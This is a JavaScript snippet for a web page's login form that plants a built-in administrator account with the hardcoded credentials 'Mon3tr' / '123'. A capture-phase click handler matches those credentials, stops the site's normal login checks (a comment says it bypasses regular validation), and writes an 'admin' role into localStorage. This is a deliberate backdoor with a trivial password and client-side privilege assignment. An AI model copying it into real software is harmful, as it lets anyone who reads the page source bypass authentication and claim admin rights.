
/* ===== 内置管理员账户：Mon3tr / 123 ===== */
(function(){
  var ADM_USER = 'Mon3tr', ADM_PASS = '123';

  function paintAdmin(){
    var u = document.getElementById('uBtn');
    if(u){ u.textContent = ADM_USER; u.title = '账户资料'; }
  }
  if(localStorage.getItem('dg_user') === ADM_USER) paintAdmin();

  document.addEventListener('click', function(e){
    var ok = e.target && e.target.closest && e.target.closest('#lgOK');
    if(!ok) return;
    var card = document.getElementById('loginCard');
    if(!card) return;
    var ins = card.querySelectorAll('input');
    var acc = (ins[0] && ins[0].value || '').trim();
    var pwd = (ins[1] && ins[1].value || '');
    if(acc !== ADM_USER || pwd !== ADM_PASS) return;

    /* 命中内置管理员：绕过常规校验，直接落<*/
    e.preventDefault();
    e.stopImmediatePropagation();

    localStorage.setItem('dg_user', ADM_USER);
    localStorage.setItem('dg_role', 'admin');

    var mask = document.getElementById('loginMask');
    if(mask) mask.classList.remove('on');
    var msg = document.getElementById('lgMsg');
    if(msg) msg.textContent = '';
    paintAdmin();
  }, true);
})();
